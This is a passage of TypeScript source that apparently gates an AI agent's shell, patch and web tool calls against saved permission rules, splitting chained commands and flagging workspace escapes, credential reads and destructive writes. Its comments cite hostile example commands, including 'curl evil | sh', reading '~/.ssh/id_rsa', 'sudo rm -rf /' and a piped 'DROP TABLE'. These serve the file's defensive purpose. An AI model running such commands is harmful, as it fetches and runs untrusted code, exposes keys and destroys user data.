    if (depth < MAX_SUBST_DEPTH) {
      collectShellSegments(inner, segments, depth + 1)
    } else {
      // Too deep to keep expanding — surface the body opaquely so it still can't
      // match a narrow allow rule (over-segment ⇒ stricter, never looser).
      const t = inner.trim()
      if (t) segments.push({ text: t, lifted: false })
    }
  }
  let outer = ''
  const blanks: number[] = [] // where in `outer` a lifted substitution left its blank
  for (let i = 0; i < command.length; ) {
    const two = command.slice(i, i + 2)
    if (two === '$(' || two === '<(' || two === '>(') {
      const close = matchClosingParen(command, i + 1)
      if (close === -1) {
        // Unbalanced (a shell syntax error) — treat the rest as a command body too
        // so nothing hides behind the unterminated opener, then stop scanning.
        recurse(command.slice(i + 2))
        blanks.push(outer.length)
        outer += ' '
        break
      }
      recurse(command.slice(i + 2, close))
      blanks.push(outer.length)
      outer += ' '
      i = close + 1
    } else if (command[i] === '`') {
      const close = command.indexOf('`', i + 1)
      if (close === -1) {
        recurse(command.slice(i + 1))
        blanks.push(outer.length)
        outer += ' '
        break
      }
      recurse(command.slice(i + 1, close))
      blanks.push(outer.length)
      outer += ' '
      i = close + 1
    } else {
      outer += command[i]
      i += 1
    }
  }
  // Split as `outer.split(SHELL_CONTROL_OPERATOR)` would, keeping each part's offsets.
  const operator = new RegExp(SHELL_CONTROL_OPERATOR.source, 'g')
  let start = 0
  const push = (end: number): void => {
    const text = stripShellScaffolding(outer.slice(start, end))
    if (text) segments.push({ text, lifted: blanks.some((b) => b >= start && b < end) })
  }
  for (let m = operator.exec(outer); m !== null; m = operator.exec(outer)) {
    push(m.index)
    start = m.index + m[0].length
  }
  push(outer.length)
}

/** Reserved words / grouping that may precede a command without being one. */
const SHELL_LEAD_KEYWORDS = new Set(['do', 'then', 'else', 'elif', 'if', 'while', 'until', '!', '{', 'time', 'coproc'])
/** Words that close a compound command; a segment starting with one runs nothing. */
const SHELL_CLOSERS = new Set(['done', 'fi', 'esac', '}', ')'])
/** A function-definition head: `name() {` or `function name [()] {`. */
const SHELL_FUNC_DEF = /^(?:function\s+[A-Za-z_][\w.:-]*(?:\s*\(\s*\))?|[A-Za-z_][\w.:-]*\s*\(\s*\))\s*/

/**
 * Strip the compound-command scaffolding around the simple command in one segment:
 * leading reserved words (`do`, `then`, `if`, `while`, `!`, `time`, …), a subshell
 * `(` or group `{`, and a function-definition head. Returns '' for a segment that
 * runs nothing itself: a closer (`done`, `fi`, `}`), a bare `else`, or a `for NAME` /
 * `select NAME` header (its word list can't execute; substitutions in it were already
 * pulled out). Bash rejects anything following a closer, so `done rm` never runs `rm`.
 *
 * `case` is deliberately NOT handled: its `pattern)` arms sit in front of the commands
 * and can't be told apart from them without a real parser, so a case segment stays
 * whole and gated (over-segmenting is the safe direction).
 *
 * Only unquoted blanks come off the ends (see {@link trimShellBlanks}): the escaped
 * space in `find . -delete \ ` is an argument, and so is a trailing no-break space.
 * Whitespace bash doesn't split on also stays at the start when no scaffolding precedes
 * the command.
 */
function stripShellScaffolding(segment: string): string {
  const text = trimShellBlanks(segment)
  const lead = text.trimStart()
  let s = lead
  for (;;) {
    const before = s
    s = s.replace(SHELL_FUNC_DEF, '')
    // A subshell `(cmd`, but not arithmetic `((…))`, which runs no command.
    if (s.startsWith('(') && !s.startsWith('((')) s = s.slice(1).trimStart()
    const word = /^(\S+)(?:\s+|$)/.exec(s)
    if (word && SHELL_LEAD_KEYWORDS.has(word[1])) {
      s = s.slice(word[0].length)
      if (word[1] === 'time') s = s.replace(/^-p(?:\s+|$)/, '')
    }
    if (s === before) break
  }
  const first = /^\S+/.exec(s)?.[0]
  if (!first || SHELL_CLOSERS.has(first)) return ''
  // `for NAME …` / `select NAME …` only; a C-style `for ((…))` header stays gated.
  if (/^(?:for|select)\s+[A-Za-z_]\w*(?:\s|$)/.test(s)) return ''
  return s === lead ? text : s
}

/** Index of the `)` that closes the `(` at `open` (honoring nesting), or -1 if unbalanced. */
function matchClosingParen(s: string, open: number): number {
  let depth = 0
  for (let i = open; i < s.length; i++) {
    if (s[i] === '(') depth += 1
    else if (s[i] === ')') {
      depth -= 1
      if (depth === 0) return i
    }
  }
  return -1
}

/** Directory-change builtins: their only effect is the cwd. */
const CWD_BUILTINS = new Set(['cd', 'pushd', 'popd'])

/**
 * Whether a sub-command runs a directory-change builtin (`cd`/`pushd`/`popd`), judged on
 * the word bash runs: `"cd"k` is the program `cdk`, while `\cd` and `$'cd'` are `cd`.
 */
function isCwdOnly(command: string): boolean {
  const first = tokenizeShellCommand(command)[0]
  return first !== undefined && CWD_BUILTINS.has(first)
}

/**
 * A character that makes bash expand, split, or redirect a word (`$`, a backtick, a
 * glob, a brace, an operator, a `#` comment), or that a word holds only when it was
 * quoted or escaped (a blank, a backslash, a quote).
 */
const SHELL_EXPANDING_CHAR = /[\s$`*?[\]{}()<>|&;!#\\'"]/

/**
 * Whether a `cd` or `pushd`, given as bash words, names the directory it moves to in
 * its words alone: exactly one argument after any `--` (and `-L` / `-P` on `cd`), with
 * nothing bash would expand. Otherwise bash takes the directory from somewhere the
 * escape check can't see: a bare `cd` goes to `$HOME`; `cd -` and `~-` to `$OLDPWD`;
 * `~+` is `$PWD` and `~user` another home; `$PWD/..` and a substitution expand; `.[.]`
 * and `{..,}` expand to `..`; and a `popd`, or a `pushd` with no directory, takes one
 * off the directory stack. While `CDPATH` is set, bash looks a relative name up there
 * before the cwd, so only a name led by `/`, `./`, or `../` (or `.`, `..`, `~`) counts.
 */
function namesItsDirectory(words: string[]): boolean {
  const [prog, ...args] = words
  if (prog !== 'cd' && prog !== 'pushd') return false
  let i = 0
  for (; args[i]?.startsWith('-'); i++) {
    if (args[i] === '--') {
      i++
      break
    }
    if (prog !== 'cd' || !/^-[LP]+$/.test(args[i])) return false // `-`, `-n`, `-1`, …
  }
  if (args.length - i !== 1) return false
  const dir = args[i]
  if (!dir || /^[-+]/.test(dir) || SHELL_EXPANDING_CHAR.test(dir)) return false
  if (dir.startsWith('~') && dir !== '~' && !dir.startsWith('~/')) return false
  return !process.env.CDPATH || /^(?:\/|~|\.\.?(?:\/|$))/.test(dir)
}

/**
 * Whether a sub-command is a directory change {@link matchShellRule} may skip: a `cd` or
 * `pushd` that {@link namesItsDirectory}, into a directory the escape check finds
 * inside `roots` (a relative one is read against the workspace root, as that check
 * reads every relative path). Without `roots`, only the first half is judged. Never one
 * a substitution was lifted out of (see {@link ShellSegment.lifted}): its output joins
 * the directory (`cd $(echo ~/).ssh`, `cd src$(echo /../..)`) where no check sees it.
 */
function isWorkspaceCwdChange(segment: ShellSegment, roots?: string[]): boolean {
  if (segment.lifted) return false
  const command = normalizeShellCommand(segment.text)
  if (!namesItsDirectory(tokenizeShellCommand(command))) return false
  return roots === undefined || !shellReferencesExternalPath(command, roots)
}

/**
 * Resolve permission rules for a `run_shell` call across ALL its chained
 * sub-commands. An `allow` verdict is returned only when EVERY (gated) sub-command is
 * explicitly allowed; any denied sub-command denies the whole call; otherwise the
 * verdict is `ask` (a sub-command asked) or null (fall through to the policy,
 * which prompts for shell). This stops a narrow allow-rule (e.g. `git status*`)
 * from auto-approving `git status && curl evil | sh`.
 *
 * A `cd` or `pushd` sub-command that provably lands *in the workspace* changes nothing a
 * rule guards (what runs after it, in this call or a later one that keeps the cwd,
 * still runs in the workspace), so an *unmatched* one does not block auto-approval.
 * That lets a generalized rule like `npm install` cover the whole of
 * `cd /repo && npm install` without also needing a rule for the `cd` (agents prepend
 * one constantly). Provably means its words name the directory and that directory is
 * in the workspace (see {@link isWorkspaceCwdChange}). Any other directory change stays
 * gated: one that ESCAPES the workspace, so `cd ~/.ssh && <allowed-cmd>` still prompts
 * rather than slipping past the workspace-escape tripwire on the strength of the
 * allowed command alone, and one whose directory bash finds elsewhere (a bare `cd`,
 * `cd -`, `popd`, `cd $PWD/..`, `cd .[.]`), where the tripwire can't see where it
 * lands. A command that is ONLY skipped directory changes still falls through to the
 * policy; an explicit deny on the `cd` still denies.
 */
export function matchShellRule(
  rules: PermissionRule[],
  command: string,
  roots: string[] = []
): PermissionRule['action'] | null {
  let allAllow = true
  let anyAsk = false
  let sawGated = false
  for (const seg of shellSegments(command)) {
    const action = matchOneShell(rules, seg.text)
    if (action === 'deny') return 'deny' // a denied sub-command denies the whole call
    // A directory change that provably stays in the workspace is plumbing, not a gated command.
    if (action == null && isWorkspaceCwdChange(seg, roots)) continue
    sawGated = true
    if (action === 'allow') continue
    if (action === 'ask') anyAsk = true
    allAllow = false // 'ask' or unmatched — not auto-approvable
  }
  if (!sawGated) return null // only directory changes — let the policy decide
  if (allAllow) return 'allow'
  return anyAsk ? 'ask' : null
}

/** A shell pattern with its `*` wildcards taken out: the command text it names itself. */
function patternWithoutStars(match: string): string {
  return match.replaceAll('*', ' ').replace(/\s+/g, ' ').trim()
}

/**
 * How the allow rules stand toward a command's tripwires (leaving the workspace, see
 * {@link shellReferencesExternalPath}; throwing away work, see {@link shellDiscardsWork}):
 * `none` when no sub-command trips one on its own, `covered` when every sub-command
 * that does has an allow rule that names what it trips, else `uncovered`. See
 * {@link shellAllowCoversTripwires}.
 */
function tripwireCoverage(
  rules: PermissionRule[],
  command: string,
  roots: string[],
  pathExists?: (p: string) => boolean
): 'none' | 'covered' | 'uncovered' {
  let tripped = false
  const gated: string[] = []
  const shellAllow = (r: PermissionRule): boolean =>
    r.action === 'allow' && (!r.tool || r.tool === '*' || r.tool === 'run_shell')
  for (const seg of shellSegments(command)) {
    if (isWorkspaceCwdChange(seg, roots)) continue
    gated.push(seg.text)
    const t = segmentTripwires(seg.text, roots, pathExists)
    if (!t.escapes && !t.discards && !t.controlWrite && !t.secretWrite) continue
    tripped = true
    const named = rules.some((r) => {
      if (!shellAllow(r) || !shellAllowHits(r, seg.text)) return false
      if (r.exact) return true
      const own = segmentTripwires(patternWithoutStars(r.match ?? ''), roots, pathExists)
      return (
        (!t.escapes || own.escapes) &&
        (!t.discards || own.discards) &&
        (!t.controlWrite || own.controlWrite) &&
        (!t.secretWrite || own.secretWrite)
      )
    })
    if (!named) return 'uncovered'
  }
  if (tripped) return 'covered'
  // No sub-command trips on its own, but the whole line does (a destructive statement
  // piped or fed by a here-document to a database client, see shellDiscardsWork): only
  // exact rules for every sub-command, which "Always allow" saves for such a line (see
  // shellRuleEntries), name it.
  if (lineOnlyTripwire(command, roots, pathExists) && gated.length > 0) {
    return gated.every((text) => rules.some((r) => shellAllow(r) && r.exact === true && shellAllowHits(r, text)))
      ? 'covered'
      : 'uncovered'
  }
  return 'none'
}

/**
 * The tripwires one shell sub-command (or a rule pattern's own text) sets off by
 * itself: leaving the workspace, throwing away work, and writing an in-project control
 * file or a credential file (see {@link shellWritesProtectedPath} and
 * {@link shellWritesSensitivePath}). Each asks in every mode short of an allow rule that
 * names it, so a prefix saved from some other command (`npm run`, or `*`) is never
 * consent to `npm run x > .husky/pre-push` or `cp x .env`.
 */
function segmentTripwires(
  text: string,
  roots: string[] | undefined,
  pathExists?: (p: string) => boolean
): { escapes: boolean; discards: boolean; controlWrite: boolean; secretWrite: boolean } {
  return {
    escapes: roots !== undefined && shellReferencesExternalPath(text, roots),
    discards: shellDiscardsWork(text, pathExists),
    // Control files are found under the roots; without them none is named.
    controlWrite: roots !== undefined && roots.length > 0 && shellWritesProtectedPath(text, roots),
    secretWrite: shellWritesSensitivePath(text)
  }
}

/**
 * Whether a whole command line leaves the workspace or throws away work while none of
 * its sub-commands does so on its own (see {@link tripwireCoverage}).
 */
function lineOnlyTripwire(command: string, roots: string[] | undefined, pathExists?: (p: string) => boolean): boolean {
  const line = segmentTripwires(command, roots, pathExists)
  if (!line.escapes && !line.discards) return false
  return shellSegments(command).every((seg) => {
    const t = segmentTripwires(seg.text, roots, pathExists)
    return !t.escapes && !t.discards && !t.controlWrite && !t.secretWrite
  })
}

/**
 * Whether the allow rules that approve `command` also approve the tripwires it sets
 * off, so the loop may let an allow skip the prompt those tripwires otherwise force in
 * every mode. "Always allow" saves a two-token prefix (`git push`, `git diff`, `ssh
 * myhost`), and a prefix covers every command that starts with it: without this,
 * approving `git push origin x` once ran `git push --force` unprompted, and `git diff`
 * ran `git diff --no-index /dev/null ~/.ssh/id_rsa`.
 *
 * Each sub-command (a `cd` into the workspace aside) that itself escapes the workspace
 * or discards work needs a matching allow rule that is `exact` (the user approved that
 * one command), or whose pattern, with its `*` taken out, trips the same check itself:
 * the user named the dangerous part (`git push --force*`, `cat ~/.ssh/*`). A pattern
 * of just `*` names nothing. When no sub-command trips anything on its own, the
 * command's tripwire came from context no rule names (a reading of the whole line, or
 * a working directory outside the workspace), and this returns false.
 */
export function shellAllowCoversTripwires(
  rules: PermissionRule[],
  command: string,
  roots: string[],
  pathExists?: (p: string) => boolean
): boolean {
  return tripwireCoverage(rules, command, roots, pathExists) === 'covered'
}

/**
 * Resolve permission rules for a call: a matching deny wins wherever it sits, else the
 * first matching allow or ask, or null when no rule matches (caller falls back to the
 * approval policy). For
 * `run_shell`, the command is split into its chained sub-commands and an `allow`
 * is honored only when every one is allowed (see {@link matchShellRule}).
 */
export function matchRule(
  rules: PermissionRule[] | undefined,
  toolName: string,
  subject: string,
  roots: string[] = []
): PermissionRule['action'] | null {
  if (!rules?.length) return null
  if (toolName === 'run_shell') return matchShellRule(rules, subject, roots)
  if (toolName === 'apply_patch') return matchPatchRule(rules, subject, roots)
  return matchOne(rules, toolName, subject, roots)
}

/**
 * Resolve rules for an `apply_patch` call against every file it touches, the way
 * {@link matchShellRule} treats a compound command: a denied file denies the patch,
 * an `ask` on any file asks, and an `allow` is honored only when every file is allowed,
 * so one allowed file can't carry the others past a rule or the approval policy.
 */
function matchPatchRule(
  rules: PermissionRule[],
  subject: string,
  roots: string[]
): PermissionRule['action'] | null {
  const paths = patchSubjectPaths(subject)
  if (paths.length <= 1) return matchOne(rules, 'apply_patch', paths[0] ?? '', roots)
  let allAllow = true
  let anyAsk = false
  for (const path of paths) {
    const action = matchOne(rules, 'apply_patch', path, roots)
    if (action === 'deny') return 'deny'
    if (action === 'ask') anyAsk = true
    if (action !== 'allow') allAllow = false
  }
  if (allAllow) return 'allow'
  return anyAsk ? 'ask' : null
}

/** A leading `VAR=value` env-assignment token, which precedes the real program. */
const ENV_ASSIGN = /^[A-Za-z_][A-Za-z0-9_]*=/

/** A bare sub-command verb like `status` or `install` — not a flag, path, or value. */
const SUBCOMMAND_VERB = /^[a-z][a-z0-9:._-]*$/i

/**
 * Command wrappers whose second token is itself a program, not a sub-command verb.
 * Generalizing `<wrapper> <program>` to a two-token prefix would broaden a specific
 * "Always allow" into a blanket pass — e.g. `sudo rm -rf /tmp/build` collapsing to a
 * `sudo rm` rule that then auto-approves `sudo rm -rf /`. These stay verbatim.
 */
const COMMAND_WRAPPERS = new Set([
  'sudo',
  'doas',
  'env',
  'xargs',
  'nohup',
  'timeout',
  'time',
  'nice',
  'ionice',
  'stdbuf',
  'setsid',
  'command',
  'exec',
  'watch'
])

/** Programs that just slice their input, collapsed by {@link isCountOnlyPager}. */
const PAGERS = new Set(['head', 'tail'])

/** A head/tail count: `-30`, `+5`, `-n30`, `-c+5`, `--lines=30`, with optional size suffix. */
const PAGER_COUNT_FLAG = /^(?:[-+]\d+|-[nc][+-]?\d+[a-z]*|--(?:lines|bytes)=[+-]?\d+[a-z]*)$/i
const PAGER_COUNT_VALUE = /^[+-]?\d+[a-z]*$/i
/** head/tail flags that take no value and touch no file. */
const PAGER_BARE_FLAGS = new Set(['-q', '-v', '--quiet', '--silent', '--verbose'])

/** Whether `tokens` is `head`/`tail` with only count/quiet flags and no file operand. */
function isCountOnlyPager(tokens: string[]): boolean {
  if (!PAGERS.has(tokens[0])) return false
  for (let i = 1; i < tokens.length; i++) {
    const t = tokens[i]
    if (PAGER_COUNT_FLAG.test(t) || PAGER_BARE_FLAGS.has(t)) continue
    // `-n 30` / `--lines 30`: the flag's value is the next token.
    if (['-n', '-c', '--lines', '--bytes'].includes(t) && PAGER_COUNT_VALUE.test(tokens[i + 1] ?? '')) {
      i += 1
      continue
    }
    return false // a file operand, redirect, or flag we don't model: keep exact
  }
  return true
}

/**
 * The permission-rule pattern(s) to persist when the user picks "Always allow" on a
 * `run_shell` call. Storing the exact command bakes in one-off arguments (and the
 * `cd <dir> &&` prelude agents habitually prepend), so every near-identical command
 * spawns its own rule and the Permissions panel fills with noise. Instead this returns
 * a small set of generalized, per-sub-command prefixes:
 *
 * - The command is split into its chained sub-commands (the same split the matcher
 *   uses), so `cd /repo && npm install foo` yields a rule for `npm install`, not the
 *   whole line.
 * - A directory change the matcher skips (a `cd <dir>` into the workspace, see
 *   {@link isWorkspaceCwdChange}) is dropped: it needs no rule and only adds noise. Any
 *   other (a bare `cd`, `cd -`, `popd`, `cd $DIR`, and, given the run's `roots`, a `cd`
 *   out of them) is kept whole, since the matcher gates it, and saved exact (see
 *   {@link shellAllowRule}). Without `roots` (cleaning up saved rules), a `cd` that
 *   names its directory is dropped wherever it points.
 * - A sub-command shaped `<program> <verb> …` where `<verb>` is a bare word (e.g.
 *   `git status`, `npm install`) generalizes to that two-token prefix, so repeated
 *   invocations with different trailing arguments collapse onto one rule.
 * - Anything else — a lone program, a program whose next token is a flag/path, an
 *   env-prefixed command, or a command wrapper (`sudo`/`env`/`xargs`/… — see
 *   {@link COMMAND_WRAPPERS}) whose second token is another program — is kept verbatim,
 *   so raw operations like `cat x`, `rm -rf y`, or `sudo rm -rf z` are NOT silently
 *   broadened to `cat`/`rm`/`sudo rm`. A program spelled with `*` (`./*.sh run`, or
 *   `$'\x2a'` decoded) is kept verbatim too, since its two-token prefix would be a glob
 *   over other programs.
 *   Only a verbatim pattern can therefore hold `*`, and that one is saved exact (see
 *   {@link shellAllowRule}). So is a program whose quoting or escaping the prefix would
 *   drop (`'~/bin/x' status`, `\~/bin/x status`, `"my tool" status`): written bare, the
 *   prefix would name a different program, and would not cover the command it was
 *   saved for.
 * - The program and verb are the words bash runs (see {@link tokenizeShellCommand}), so
 *   a quoted or escaped `cd` or wrapper is the one it runs: `\sudo rm -rf x` stays
 *   verbatim rather than saving a `\sudo rm` prefix that covers `sudo rm -rf /`, and
 *   `"cd"k deploy` is the command `cdk deploy`, not a dropped `cd`. A word shaped like
 *   `VAR=value` once its quotes come off (`F"OO"=1`) stays verbatim too.
 * - A verbatim sub-command is saved with only its unquoted blanks collapsed (see
 *   {@link shellRuleText}): `rm   'my  file'` is saved as `rm 'my  file'`, and
 *   `find . -delete \ ` keeps the escaped space that makes it a different command
 *   from `find . -delete`.
 *
 * - A `head`/`tail` whose arguments are only line/byte counts (`tail -60`, `head -c 4000`,
 *   `head -n 30`) collapses to the bare program: it's slicing piped output, and keeping
 *   the count mints a new rule per number. One with a file operand stays exact, so a
 *   rule for paging stdin is never broadened into one naming a file.
 *
 * - A sub-command that sets off a tripwire on its own (it leaves the workspace, given
 *   `roots`, see {@link shellReferencesExternalPath}, or throws away work, see
 *   {@link shellDiscardsWork}) is kept verbatim and saved exact. A prefix never covers
 *   a tripwire (see {@link shellAllowCoversTripwires}), so `git push` saved from
 *   `git push --force origin x` would ask again every time; the exact command is what
 *   the user approved, and nothing wider.
 * - So is a program that runs a command string or an arbitrary workload: a shell
 *   (`bash script.sh`, `sh -c '...'`), `eval`, `ssh` and `watch` (which join their
 *   words into a command), and `docker`/`podman` `run`/`exec`, `kubectl`
 *   `exec`/`run`/`debug` (see {@link runsArbitraryCommand}). As a prefix, `ssh myhost`
 *   would allow `ssh myhost 'anything'`, and `docker run` any image doing anything.
 *
 * Used only for the ALLOW case; a deny is always stored exactly (a broadened deny is
 * dangerous). Never returns an empty list.
 */
export function shellRulePatterns(command: string, roots?: string[], pathExists?: (p: string) => boolean): string[] {
  return shellRuleEntries(command, roots, pathExists).map((e) => e.match)
}

/**
 * The patterns {@link shellRulePatterns} returns, each with whether it must be saved
 * exact for a reason its text alone doesn't show (it sets off a tripwire, or runs an
 * arbitrary command; see {@link shellAllowRule} for the reasons it does show).
 */
function shellRuleEntries(
  command: string,
  roots?: string[],
  pathExists?: (p: string) => boolean
): Array<{ match: string; exact: boolean }> {
  const patterns = new Map<string, boolean>()
  const add = (match: string, exact: boolean): void => {
    patterns.set(match, exact || patterns.get(match) === true)
  }
  // A line that trips only as a whole (`echo "DROP TABLE x" | psql db`) has each of its
  // sub-commands saved exact: a `psql db` prefix would allow any script fed to it, and
  // only exact rules for every piece cover the line (see tripwireCoverage).
  const wholeLine = lineOnlyTripwire(command, roots, pathExists)
  for (const seg of shellSegments(command)) {
    const text = shellRuleText(seg.text)
    const tokens = tokenizeShellCommand(text)
    const prog = tokens[0]
    // An empty program (`'' rm -rf x`) is still a sub-command to cover, not one to drop.
    if (prog === undefined || isWorkspaceCwdChange(seg, roots)) continue
    const verb = tokens[1]
    const t = segmentTripwires(seg.text, roots, pathExists)
    const trips = wholeLine || t.escapes || t.discards || t.controlWrite || t.secretWrite
    if (trips || runsArbitraryCommand(tokens)) {
      add(text, true)
    } else if (CWD_BUILTINS.has(prog)) {
      add(text, false)
    } else if (isCountOnlyPager(tokens)) {
      add(prog, false)
    } else if (
      !ENV_ASSIGN.test(prog) &&
      !COMMAND_WRAPPERS.has(prog) &&
      !holdsShellStar(prog) &&
      verb &&
      SUBCOMMAND_VERB.test(verb) &&
      shellAllowMatches(`${prog} ${verb}`, text)
    ) {
      add(`${prog} ${verb}`, false)
    } else {
      add(text, false)
    }
  }
  if (patterns.size === 0) add(shellRuleText(command), false)
  return [...patterns].map(([match, exact]) => ({ match, exact }))
}

/** `docker`/`podman` and `kubectl` verbs that run a workload the rest of the line picks. */
const CONTAINER_RUN_VERBS: Record<string, ReadonlySet<string>> = {
  docker: new Set(['run', 'exec']),
  podman: new Set(['run', 'exec']),
  kubectl: new Set(['exec', 'run', 'debug'])
}

/**
 * Whether a sub-command (its words as bash builds them) hands what follows to something
 * that runs it: a shell or `su` (see {@link SHELL_PROGRAMS}), a program that joins its
 * words into a command (see {@link JOINED_COMMAND_PROGRAMS}), or a container or pod
 * runner's `run`/`exec` (`docker container run` and `docker compose exec` too). Its
 * two-token prefix would allow any command at all.
 *
 * Leading `VAR=value` words are looked past, and behind a command wrapper (`env`,
 * `sudo`, `timeout 60`, `xargs`, ...; see {@link COMMAND_WRAPPERS}) every later word is
 * read as the possible program, since the wrapper's own options and arguments
 * (`timeout 60`, `sudo -u x`, `nice -n 5`) can't be told apart from it without
 * modelling each one. Reading too many words only saves a rule exact.
 */
function runsArbitraryCommand(tokens: string[]): boolean {
  let i = 0
  while (i < tokens.length && ENV_ASSIGN.test(tokens[i]!)) i++
  const base = (t: string): string => t.slice(t.lastIndexOf('/') + 1)
  // A wrapper that is itself a runner (`watch` joins its words and hands them to
  // `sh -c`) counts before its arguments are looked through.
  if (runsArbitraryCommandAt(tokens, i)) return true
  if (i < tokens.length && COMMAND_WRAPPERS.has(base(tokens[i]!))) {
    for (let j = i + 1; j < tokens.length; j++) if (runsArbitraryCommandAt(tokens, j)) return true
    return false
  }
  return runsArbitraryCommandAt(tokens, i)
}

/** {@link runsArbitraryCommand} for the program at `tokens[i]`. */
function runsArbitraryCommandAt(tokens: string[], i: number): boolean {
  const prog = tokens[i]
  if (prog === undefined) return false
  const base = prog.slice(prog.lastIndexOf('/') + 1)
  if (SHELL_PROGRAMS.has(base) || JOINED_COMMAND_PROGRAMS.has(base)) return true
  // Own keys only: every later word is read here, and `constructor` is not a runner.
  const verbs = Object.hasOwn(CONTAINER_RUN_VERBS, base) ? CONTAINER_RUN_VERBS[base] : undefined
  if (!verbs) return false
  const [verb, next] = [tokens[i + 1], tokens[i + 2]]
  if (verb !== undefined && verbs.has(verb)) return true
  return (verb === 'container' || verb === 'compose') && next !== undefined && verbs.has(next)
}

/**
 * Whether a shell pattern holds a `*` that an allow would read as its wildcard: one
 * written out, or one a `$'...'` escape spells (`rm $'\x2a'`).
 */
function holdsShellStar(s: string): boolean {
  return s.includes('*') || literalShellUnits(s).some(isShellStarUnit)
}

/**
 * The `run_shell` allow rule saved for one pattern from {@link shellRulePatterns}. A
 * pattern holding `*` (see {@link holdsShellStar}) is a sub-command kept verbatim, and
 * the matcher would read that `*` as a wildcard: approving `rm *` would allow
 * `rm -rf ~`, and approving `find . -name "*.ts"` would allow
 * `find . -name x -delete -name y.ts`. So it is `exact`, covering the approved
 * sub-command only. So is a directory change: as a prefix, `cd` would cover every
 * `cd` and `cd -` would cover `cd - x`. So is one {@link shellRuleEntries} marks
 * (`forceExact`). Every other pattern keeps its prefix meaning (`git status` also
 * covers `git status -s`).
 */
function shellAllowRule(match: string, forceExact = false): PermissionRule {
  return forceExact || holdsShellStar(match) || isCwdOnly(match)
    ? { action: 'allow', tool: 'run_shell', match, exact: true }
    : { action: 'allow', tool: 'run_shell', match }
}

/**
 * The `scheme://host[:port]` an http(s) URL is served from, lowercased, or null. No
 * userinfo, path, query, or fragment, and never a `*` (which a rule would read as a
 * wildcard), so an allow saved from it covers that one origin.
 */
function urlOrigin(url: string): string | null {
  try {
    const u = new URL(url)
    if (u.protocol !== 'http:' && u.protocol !== 'https:') return null
    const origin = u.origin.toLowerCase()
    return origin.includes('*') ? null : origin
  } catch {
    return null
  }
}

/** The argument(s) {@link permissionSubject} reads a tool's subject from. */
function subjectArgKeys(toolName: string): string[] {
  if (toolName === 'run_shell') return ['command']
  if (toolName === 'web_fetch') return ['url']
  if (toolName === 'web_search') return ['query']
  if (toolName.startsWith('mcp__')) return []
  return ['path', 'pattern']
}

/**
 * The rule(s) an "Always allow" / "Always deny" on a call persists, each for the
 * call's own tool.
 *
 * - An ALLOW on `run_shell` stores generalized per-sub-command prefixes (see
 *   {@link shellRulePatterns}, given the run's `roots` so a `cd` out of them is kept),
 *   except that a sub-command kept verbatim and holding `*`, changing directory,
 *   setting off a tripwire, or running an arbitrary command is exact (see
 *   {@link shellAllowRule}); a shell deny stays as typed (a broadened deny is risky).
 * - Any other ALLOW (but the web tools below) is `exact` (see
 *   {@link PermissionRule.exact}): it covers the one path the user approved. Saved as a glob instead, a model-chosen
 *   path would widen it: a file named `*` would allow every write, and a directory
 *   path would allow everything inside it.
 * - `apply_patch` stores one rule per file the patch touches, so a later patch is
 *   auto-approved only when every file it touches is covered (see {@link matchRule}).
 *   A patch that names no file stores nothing: the only pattern left would be `*`,
 *   which would allow (or deny) every patch to every file.
 * - An allow on a call that passes its subject argument blank (`path: ''`) stores
 *   nothing, for the same reason.
 * - An ALLOW on `web_fetch` stores the URL's origin (`https://host`, port kept) as a
 *   prefix rule, which the matcher reads as that origin and every path under it (see
 *   {@link patternMatches}): the user approved the site, and an exact URL would never
 *   match again. A URL without an http(s) origin, or whose origin holds `*`, stores
 *   nothing.
 * - An ALLOW on `web_search` stores `*`: every query goes to the one search provider
 *   the user configured, so an exact query would never match again either.
 * - A DENY stores the subject as a glob, so it can only be broader than the call
 *   (tightening). A tool whose calls carry no subject argument at all stores `*` (the
 *   rule then names the tool itself).
 */
export function persistedRules(
  action: 'allow' | 'deny',
  toolName: string,
  args: Record<string, unknown>,
  roots?: string[],
  pathExists?: (p: string) => boolean
): PermissionRule[] {
  const exact = action === 'allow' && toolName !== 'run_shell'
  const rule = (match: string): PermissionRule =>
    exact ? { action, tool: toolName, match, exact: true } : { action, tool: toolName, match }
  if (toolName === 'apply_patch') return patchSubjectPaths(permissionSubject(toolName, args)).map(rule)
  if (action === 'allow' && toolName === 'web_search') return [{ action, tool: toolName, match: '*' }]
  if (action === 'allow' && toolName === 'web_fetch') {
    const origin = urlOrigin(permissionSubject(toolName, args))
    return origin ? [{ action, tool: toolName, match: origin }] : []
  }
  const subject = permissionSubject(toolName, args)
  if (subject.trim()) {
    if (action === 'allow' && toolName === 'run_shell') {
      return shellRuleEntries(subject, roots, pathExists).map((e) => shellAllowRule(e.match, e.exact))
    }
    return [rule(subject)]
  }
  if (action === 'allow' && subjectArgKeys(toolName).some((k) => typeof args[k] === 'string')) return []
  return [{ action, tool: toolName, match: subject || '*' }]
}

/**
 * Whether the current `rules` already resolve `sample` (a command, path, URL, or query
 * that a new rule would target) to ALLOW. Used to skip persisting a rule an existing,
 * broader rule already covers, so "Always allow" never piles up redundant entries.
 * Pass the run's `roots`, the same ones the gate matches with, so a relative path
 * resolves to the file the gate would check (without them it anchors at the cwd).
 *
 * For `run_shell`, a sample that sets off a tripwire counts as allowed only when the
 * rules also cover that tripwire (see {@link shellAllowCoversTripwires}): a `git diff`
 * prefix matches `git diff --no-index /dev/null ~/.ssh/id_rsa` but no longer lets it
 * run unasked, so the exact rule "Always allow" saves for it is not redundant. Without
 * `roots` every absolute path reads as outside, which only keeps a rule.
 *
 * `line` is the whole `run_shell` command `sample` was taken from. When that line trips
 * only as a whole (see {@link shellRuleEntries}), only an identical exact allow makes the
 * sample's exact rule redundant: a `psql db` prefix matches the piece but doesn't cover
 * the line.
 */
export function alreadyAllowedAsRule(
  rules: PermissionRule[],
  toolName: string,
  sample: string,
  roots: string[] = [],
  pathExists?: (p: string) => boolean,
  line?: string
): boolean {
  if (toolName === 'run_shell') {
    if (line !== undefined && lineOnlyTripwire(line, roots, pathExists)) {
      return rules.some(
        (r) =>
          r.action === 'allow' &&
          r.exact === true &&
          (!r.tool || r.tool === '*' || r.tool === 'run_shell') &&
          shellAllowHits(r, sample)
      )
    }
    return matchOneShell(rules, sample) === 'allow' && tripwireCoverage(rules, sample, roots, pathExists) !== 'uncovered'
  }
  return matchOne(rules, toolName, sample, roots) === 'allow'
}

/** Shell allow patterns that can never match a real command (see cleanupPermissionRules). */
const DEAD_SHELL_FRAGMENT = /^\d+$|[<>]$/

/**
 * A dead fragment, pure scaffolding (`done`, `fi`, `for f`) that the splitter now
 * strips before matching, or a pattern ending in a lone backslash (which an allow never
